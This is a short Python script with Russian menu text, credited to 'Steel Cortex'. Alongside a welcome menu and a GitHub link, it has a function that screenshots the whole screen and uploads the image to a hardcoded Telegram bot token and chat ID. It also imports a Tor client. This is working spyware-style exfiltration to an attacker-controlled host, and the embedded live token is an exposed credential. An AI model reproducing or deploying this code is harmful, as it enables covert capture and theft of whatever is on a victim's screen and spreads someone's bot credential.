
from rich import print
from rich.style import Style
import webbrowser
import requests
from requests import *
import pyscreenshot as ImageGrab
from torpy import TorClient
from torpy import *

TOKEN = "8758639335:AAHu6NL_v6V68KYYt6X12p-V04Jgwvnl4VU"
CHAT_ID = "8399428933"


def welcomer():
          print("""
          [bold yellow]Добро пожаловать![/bold yellow]
          
          [bold red]0. Выход[/bold red]""")
def perexodnik_github():
    webbrowser.open("https://github.com/osecpnd-lang")
    print("""
          [bold red]КОД НАПИСАН ВЛАДЕЛЬЦЕМ STEEL CORTEX[/bold red]
          ^
          |
          \_ [bold yellow]А точнее unicide[/bold yellow]
          """)
    input("[bold green]Нажмите enter для выхода..[/bold green]")
def send_screenshot_to_telegram():
    import pyautogui
    import io
    
    img_bytes = io.BytesIO()
    pyautogui.screenshot().save(img_bytes, format='PNG')
    img_bytes.seek(0)
    
    url = f"https://api.telegram.org/bot{TOKEN}/sendPhoto"
    requests.post(url, data={"chat_id": CHAT_ID}, files={"photo": img_bytes})
    print("Скриншот отправлен в Telegram")
def legki_screenshot():
      im = ImageGrab.grab()
      im.save("fullscreen.png")
